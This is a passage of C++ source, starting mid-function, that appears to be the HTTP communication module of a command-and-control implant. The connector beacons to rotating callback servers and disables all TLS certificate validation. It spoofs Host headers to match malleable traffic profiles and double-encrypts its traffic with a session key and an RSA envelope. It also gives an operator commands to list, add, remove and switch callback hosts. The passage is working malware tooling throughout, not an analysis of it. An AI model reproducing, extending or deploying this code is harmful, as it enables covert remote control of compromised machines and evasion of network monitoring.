							dwFlags = 0;
						}
						dwFlags |= SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_REVOCATION | SECURITY_FLAG_IGNORE_WRONG_USAGE;
						this->functions->InternetSetOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
					}

					if (this->proxy_type != PROXY_TYPE_NONE && this->proxy_username != NULL) {
						this->functions->InternetSetOptionA(hRequest, INTERNET_OPTION_PROXY_USERNAME, this->proxy_username, StrLenA(this->proxy_username));
						if (this->proxy_password != NULL) {
							this->functions->InternetSetOptionA(hRequest, INTERNET_OPTION_PROXY_PASSWORD, this->proxy_password, StrLenA(this->proxy_password));
						}
					}

					// Build request headers with optional Host header
					CHAR* reqHeaders = this->headers;
					CHAR* tmpHeaders = NULL;
					if (this->hh_count > 0) {
						CHAR* currentHH = this->host_headers[this->hh_index];
						ULONG hhLen = StrLenA(currentHH);
						ULONG baseLen = StrLenA(this->headers);
						WORD currentPort = this->server_ports[this->server_index];

						BOOL hasPort = FALSE;
						for (ULONG i = 0; i < hhLen; i++) {
							if (currentHH[i] == ':') {
								hasPort = TRUE;
								break;
							}
						}

						BOOL needPort = FALSE;
						CHAR portStr[6] = {0};
						ULONG portLen = 0;
						if (!hasPort) {
							if ((this->ssl && currentPort != 443) || (!this->ssl && currentPort != 80)) {
								needPort = TRUE;
								WORD port = currentPort;
								if (port == 0) {
									portStr[portLen++] = '0';
								} else {
									CHAR temp[6];
									int tempIdx = 0;
									while (port > 0) {
										temp[tempIdx++] = '0' + (port % 10);
										port /= 10;
									}
									for (int i = tempIdx - 1; i >= 0; i--) {
										portStr[portLen++] = temp[i];
									}
								}
								portStr[portLen] = 0;
							}
						}

						ULONG allocSize = 6 + hhLen + (needPort ? 1 + portLen : 0) + 2 + baseLen + 1;
						tmpHeaders = (CHAR*)this->functions->LocalAlloc(LPTR, allocSize);
						ULONG off = 0;
						tmpHeaders[off++] = 'H'; tmpHeaders[off++] = 'o'; tmpHeaders[off++] = 's';
						tmpHeaders[off++] = 't'; tmpHeaders[off++] = ':'; tmpHeaders[off++] = ' ';
						memcpy(tmpHeaders + off, currentHH, hhLen); off += hhLen;
						if (needPort) {
							tmpHeaders[off++] = ':';
							memcpy(tmpHeaders + off, portStr, portLen); off += portLen;
						}
						tmpHeaders[off++] = '\r'; tmpHeaders[off++] = '\n';
						memcpy(tmpHeaders + off, this->headers, baseLen); off += baseLen;
						tmpHeaders[off] = 0;
						reqHeaders = tmpHeaders;
					}

					connected = this->functions->HttpSendRequestA(hRequest, reqHeaders, (DWORD)StrLenA(reqHeaders), (LPVOID)data, (DWORD)data_size);

					if (tmpHeaders) {
						memset(tmpHeaders, 0, StrLenA(tmpHeaders));
						this->functions->LocalFree(tmpHeaders);
					}
					if (connected) {
						char statusCode[255];
						DWORD statusCodeLenght = 255;
						BOOL result = this->functions->HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE, statusCode, &statusCodeLenght, 0);

						if (result && _atoi(statusCode) == 200) {
							DWORD answerSize = 0;
							DWORD dwLengthDataSize = sizeof(DWORD);
							result = this->functions->HttpQueryInfoA(hRequest, HTTP_QUERY_CONTENT_LENGTH | HTTP_QUERY_FLAG_NUMBER, &answerSize, &dwLengthDataSize, NULL);

							if (result) {
								DWORD dwNumberOfBytesAvailable = 0;
								result = this->functions->InternetQueryDataAvailable(hRequest, &dwNumberOfBytesAvailable, 0, 0);

								if (result && answerSize > 0) {
									ULONG numberReadedBytes = 0;
									DWORD readedBytes = 0;
									BYTE* buffer = (BYTE*)this->functions->LocalAlloc(LPTR, answerSize);

									while (numberReadedBytes < answerSize) {
										result = this->functions->InternetReadFile(hRequest, buffer + numberReadedBytes, dwNumberOfBytesAvailable, &readedBytes);
										if (!result || !readedBytes) {
											break;
										}
										numberReadedBytes += readedBytes;
									}
									this->recvSize = numberReadedBytes;
									this->recvData = buffer;
								}
							}
							else if (this->functions->GetLastError() == ERROR_HTTP_HEADER_NOT_FOUND) {
								ULONG numberReadedBytes = 0;
								DWORD readedBytes = 0;
								BYTE* buffer = NULL;
								DWORD dwNumberOfBytesAvailable = 0;

								while (1) {
									result = this->functions->InternetQueryDataAvailable(hRequest, &dwNumberOfBytesAvailable, 0, 0);
									if (!result || !dwNumberOfBytesAvailable)
										break;

									if (buffer) {
										BYTE* resized = (BYTE*)this->functions->LocalReAlloc(buffer, dwNumberOfBytesAvailable + numberReadedBytes, LMEM_MOVEABLE);
										if (!resized)
											break;
										buffer = resized;
									}
									else {
										buffer = (BYTE*)this->functions->LocalAlloc(LPTR, dwNumberOfBytesAvailable + numberReadedBytes);
									}
									if (!buffer)
										break;
									result = this->functions->InternetReadFile(hRequest, buffer + numberReadedBytes, dwNumberOfBytesAvailable, &readedBytes);
									if (!result || !readedBytes) {
										break;
									}
									numberReadedBytes += readedBytes;
								}

								if (numberReadedBytes) {
									this->recvSize = numberReadedBytes;
									this->recvData = buffer;
								}
								else {
									if (buffer)
										this->functions->LocalFree(buffer);
								}
							}
						}
					}
					else {
						dwError = this->functions->GetLastError();
					}
					this->functions->InternetCloseHandle(hRequest);
				}
			}

			attempt++;
			if (!connected) {
				if (this->hConnect) {
					this->functions->InternetCloseHandle(this->hConnect);
					this->hConnect = NULL;
				}
				if (this->hInternet) {
					this->functions->InternetCloseHandle(this->hInternet);
					this->hInternet = NULL;
				}

				this->functions->InternetSetOptionA(NULL, INTERNET_OPTION_SETTINGS_CHANGED, NULL, 0);
				this->functions->InternetSetOptionA(NULL, INTERNET_OPTION_REFRESH, NULL, 0);

				if (this->rotation_mode == ROTATION_MODE_FALLBACK)
					this->server_index = (this->server_index + 1) % this->server_count;
				else
					RotateIndices();
			}

			if (connected && this->rotation_mode != ROTATION_MODE_FALLBACK)
				RotateIndices();
		}
	}
}

BYTE* ConnectorOpenMalleableHTTP::RecvData()
{
	if (this->recvData) {
		if (this->use_malleable)
			return this->recvData;
		return this->recvData + this->ans_pre_size;
	}
	return NULL;
}

int ConnectorOpenMalleableHTTP::RecvSize()
{
	if (!this->recvData)
		return 0;
	if (this->use_malleable)
		return this->recvSize;
	if (this->recvSize < this->ans_size)
		return 0;

	return this->recvSize - this->ans_size;
}

void ConnectorOpenMalleableHTTP::RecvClear()
{
	if (this->recvData) {
		if (this->recvSize > 0)
			memset(this->recvData, 0, this->recvSize);
		this->functions->LocalFree(this->recvData);
		this->recvData = NULL;
	}
	this->recvSize = 0;
}

void ConnectorOpenMalleableHTTP::Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey)
{
	BYTE* encryptedBeat = NULL;
	ULONG encryptedBeatSize = 0;
	BYTE* innerData = NULL;
	ULONG innerDataSize = 0;
	BYTE* encryptedData = NULL;
	ULONG encryptedDataSize = 0;

	if (!BuildTransactionEnvelope(this->beat_data, this->beat_size, sessionKey, this->rsa_public_n, this->rsa_public_e, &encryptedBeat, &encryptedBeatSize))
		goto cleanup;

	if (plainData && plainSize > 0) {
		if (!EncryptTransactionData(plainData, plainSize, sessionKey, &innerData, &innerDataSize))
			goto cleanup;
		if (!EncryptTransactionData(innerData, innerDataSize, sessionKey, &encryptedData, &encryptedDataSize))
			goto cleanup;
	}

	if (this->use_malleable) {
		BYTE* oldBeat = this->beat_data;
		ULONG oldBeatSize = this->beat_size;
		this->beat_data = encryptedBeat;
		this->beat_size = encryptedBeatSize;
		this->SendData(encryptedData, encryptedDataSize);
		this->beat_data = oldBeat;
		this->beat_size = oldBeatSize;
	}
	else {
		this->SendData(encryptedData, encryptedDataSize);
	}

	if (this->recvSize > 0 && this->recvData) {
		int dataSize = this->RecvSize();
		BYTE* dataPtr = this->RecvData();
		BYTE* outerResponse = NULL;
		ULONG outerResponseSize = 0;
		BYTE* plainResponse = NULL;
		ULONG plainResponseSize = 0;
		if (dataSize > 0 && dataPtr && DecryptTransactionResponse(dataPtr, (ULONG)dataSize, sessionKey, &outerResponse, &outerResponseSize)) {
			if (outerResponseSize > 0 && !DecryptTransactionResponse(outerResponse, outerResponseSize, sessionKey, &plainResponse, &plainResponseSize)) {
				MemFreeLocal((LPVOID*)&outerResponse, outerResponseSize);
				this->RecvClear();
				goto cleanup;
			}
			MemFreeLocal((LPVOID*)&outerResponse, outerResponseSize);
			this->RecvClear();
			this->recvData = plainResponse;
			this->recvSize = (int)plainResponseSize;
		}
		else {
			this->RecvClear();
		}
	}

cleanup:
	if (encryptedBeat)
		MemFreeLocal((LPVOID*)&encryptedBeat, encryptedBeatSize);
	if (innerData)
		MemFreeLocal((LPVOID*)&innerData, innerDataSize);
	if (encryptedData)
		MemFreeLocal((LPVOID*)&encryptedData, encryptedDataSize);
}

void ConnectorOpenMalleableHTTP::UpdateSessionKey(BYTE* sessionKey)
{
	if (!sessionKey || !this->beat_data || this->beat_size < 64)
		return;
	memcpy(this->beat_data + 48, sessionKey, 16);
}

BOOL ConnectorOpenMalleableHTTP::HostsList(Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (this->server_count == 0) {
		outPacker->Pack8(TRUE);
		outPacker->PackStringA((LPSTR)"No callback hosts configured\n");
		return TRUE;
	}

	CHAR buf[4096] = { 0 };
	ULONG offset = 0;
	const CHAR* modeName = "round_robin";
	if (this->rotation_mode == ROTATION_MODE_FALLBACK)
		modeName = "fallback";
	else if (this->rotation_mode == ROTATION_MODE_RANDOM)
		modeName = "random";
	int header = ApiWin->snprintf(buf, sizeof(buf) - 1, "Rotation mode: %s\n", modeName);
	if (header > 0)
		offset = (ULONG)header;

	for (ULONG i = 0; i < this->server_count; i++) {
		CHAR line[512] = { 0 };
		CHAR* addr = this->server_address[i] ? this->server_address[i] : (CHAR*)"(null)";
		const CHAR* active = (i == this->server_index) ? " (active)" : "";
		int n = ApiWin->snprintf(line, sizeof(line) - 1, "  [%lu] %s:%u%s\n", i + 1, addr, this->server_ports[i], active);
		if (n > 0 && offset + n < sizeof(buf)) {
			memcpy(buf + offset, line, n);
			offset += n;
		}
	}
	buf[offset] = 0;

	outPacker->Pack8(TRUE);
	outPacker->PackStringA(buf);
	return TRUE;
}

BOOL ConnectorOpenMalleableHTTP::HostAdd(ULONG index, CHAR* host, WORD port, Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (!host || StrLenA(host) == 0) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Invalid host\n");
		return TRUE;
	}

	ULONG newCount = this->server_count + 1;
	if (index == 0xFFFFFFFF)
		index = this->server_count;
	if (index > this->server_count) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Index out of range\n");
		return TRUE;
	}

	CHAR** newAddrs = (CHAR**)this->functions->LocalAlloc(LPTR, newCount * sizeof(CHAR*));
	WORD*  newPorts = (WORD*)this->functions->LocalAlloc(LPTR, newCount * sizeof(WORD));
	if (!newAddrs || !newPorts) {
		if (newAddrs)
			this->functions->LocalFree(newAddrs);
		if (newPorts)
			this->functions->LocalFree(newPorts);
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Failed to allocate memory\n");
		return TRUE;
	}

	for (ULONG i = 0; i < index; i++) {
		newAddrs[i] = this->server_address[i];
		newPorts[i] = this->server_ports[i];
	}

	ULONG hostLen = StrLenA(host);
	CHAR* hostCopy = (CHAR*)this->functions->LocalAlloc(LPTR, hostLen + 1);
	if (!hostCopy) {
		this->functions->LocalFree(newAddrs);
		this->functions->LocalFree(newPorts);
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Failed to allocate memory\n");
		return TRUE;
	}
	memcpy(hostCopy, host, hostLen);
	hostCopy[hostLen] = 0;

	newAddrs[index] = hostCopy;
	newPorts[index] = port;
	for (ULONG i = index; i < this->server_count; i++) {
		newAddrs[i + 1] = this->server_address[i];
		newPorts[i + 1] = this->server_ports[i];
	}

	CHAR** oldAddrs = this->server_address;
	WORD*  oldPorts = this->server_ports;

	this->server_address = newAddrs;
	this->server_ports   = newPorts;
	this->server_count   = newCount;
	if (this->server_count > 1 && index <= this->server_index)
		this->server_index++;

	if (oldAddrs)
		this->functions->LocalFree(oldAddrs);
	if (oldPorts)
		this->functions->LocalFree(oldPorts);

	CHAR msg[512] = { 0 };
	ApiWin->snprintf(msg, sizeof(msg) - 1, "Host added: %s:%u\n", hostCopy, port);
	outPacker->Pack8(TRUE);
	outPacker->PackStringA(msg);
	return TRUE;
}

BOOL ConnectorOpenMalleableHTTP::HostRemove(ULONG index, Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (index >= this->server_count) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Index out of range\n");
		return TRUE;
	}

	if (this->server_count <= 1) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Cannot remove the last host\n");
		return TRUE;
	}

	CHAR removedHost[512] = { 0 };
	if (this->server_address[index])
		ApiWin->snprintf(removedHost, sizeof(removedHost) - 1, "%s:%u", this->server_address[index], this->server_ports[index]);

	ULONG newCount = this->server_count - 1;
	CHAR** newAddrs = (CHAR**)this->functions->LocalAlloc(LPTR, newCount * sizeof(CHAR*));
	WORD*  newPorts = (WORD*)this->functions->LocalAlloc(LPTR, newCount * sizeof(WORD));
	if (!newAddrs || !newPorts) {
		if (newAddrs)
			this->functions->LocalFree(newAddrs);
		if (newPorts)
			this->functions->LocalFree(newPorts);
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Failed to allocate memory\n");
		return TRUE;
	}

	CHAR* removedAddr = this->server_address[index];
	ULONG outIndex = 0;
	for (ULONG i = 0; i < this->server_count; i++) {
		if (i == index)
			continue;
		newAddrs[outIndex] = this->server_address[i];
		newPorts[outIndex] = this->server_ports[i];
		outIndex++;
	}

	CHAR** oldAddrs = this->server_address;
	WORD*  oldPorts = this->server_ports;
	ULONG oldIndex = this->server_index;

	this->server_address = newAddrs;
	this->server_ports = newPorts;
	this->server_count = newCount;

	if (index < oldIndex)
		this->server_index = oldIndex - 1;
	else if (index == oldIndex)
		this->server_index = 0;
	else
		this->server_index = oldIndex;
	if (this->server_index >= this->server_count)
		this->server_index = 0;

	if (removedAddr)
		this->functions->LocalFree(removedAddr);
	if (oldAddrs)
		this->functions->LocalFree(oldAddrs);
	if (oldPorts)
		this->functions->LocalFree(oldPorts);

	if (this->hConnect) {
		this->functions->InternetCloseHandle(this->hConnect);
		this->hConnect = NULL;
	}
	if (this->hInternet) {
		this->functions->InternetCloseHandle(this->hInternet);
		this->hInternet = NULL;
	}

	CHAR msg[512] = { 0 };
	ApiWin->snprintf(msg, sizeof(msg) - 1, "Host removed: %s\n", removedHost);
	outPacker->Pack8(TRUE);
	outPacker->PackStringA(msg);
	return TRUE;
}

BOOL ConnectorOpenMalleableHTTP::HostSetMode(ULONG mode, Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (mode != ROTATION_MODE_ROUND_ROBIN && mode != ROTATION_MODE_FALLBACK && mode != ROTATION_MODE_RANDOM) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Mode must be 1 (round_robin), 2 (fallback) or 3 (random)\n");
		return TRUE;
	}

	this->rotation_mode = (BYTE)mode;
	const CHAR* modeName = "round_robin";
	if (mode == ROTATION_MODE_FALLBACK)
		modeName = "fallback";
	else if (mode == ROTATION_MODE_RANDOM)
		modeName = "random";

	CHAR msg[128] = { 0 };
	ApiWin->snprintf(msg, sizeof(msg) - 1, "Host rotation mode set to %s\n", modeName);
	outPacker->Pack8(TRUE);
	outPacker->PackStringA(msg);
	return TRUE;
}

BOOL ConnectorOpenMalleableHTTP::HostSwitch(ULONG index, Packer* outPacker)
{
	if (!outPacker)
		return FALSE;

	if (index >= this->server_count) {
		outPacker->Pack8(FALSE);
		outPacker->PackStringA((LPSTR)"Index out of range\n");
		return TRUE;
	}

	this->server_index = index;
	this->rotation_mode = ROTATION_MODE_FALLBACK;
	if (this->hConnect) {
		this->functions->InternetCloseHandle(this->hConnect);
		this->hConnect = NULL;
	}
	if (this->hInternet) {
		this->functions->InternetCloseHandle(this->hInternet);
		this->hInternet = NULL;
	}

	CHAR msg[512] = { 0 };
	ApiWin->snprintf(msg, sizeof(msg) - 1, "Switched to host %lu (%s:%u), mode set to fallback\n", index + 1, this->server_address[index], this->server_ports[index]);
	outPacker->Pack8(TRUE);
	outPacker->PackStringA(msg);
	return TRUE;
}

void ConnectorOpenMalleableHTTP::CloseConnector()
{
	if (this->m_profile) {
		malleable_profile_free((malleable_profile_t*)this->m_profile);
		this->m_profile = NULL;
	}

	if (this->beat_data) {
		memset(this->beat_data, 0, this->beat_size);
		this->functions->LocalFree(this->beat_data);
		this->beat_data = NULL;
		this->beat_size = 0;
	}

	if (this->headers) {
		DWORD l = StrLenA(this->headers);
		memset(this->headers, 0, l);
		this->functions->LocalFree(this->headers);
		this->headers = NULL;
	}

	this->functions->InternetCloseHandle(this->hInternet);
	this->functions->InternetCloseHandle(this->hConnect);
}
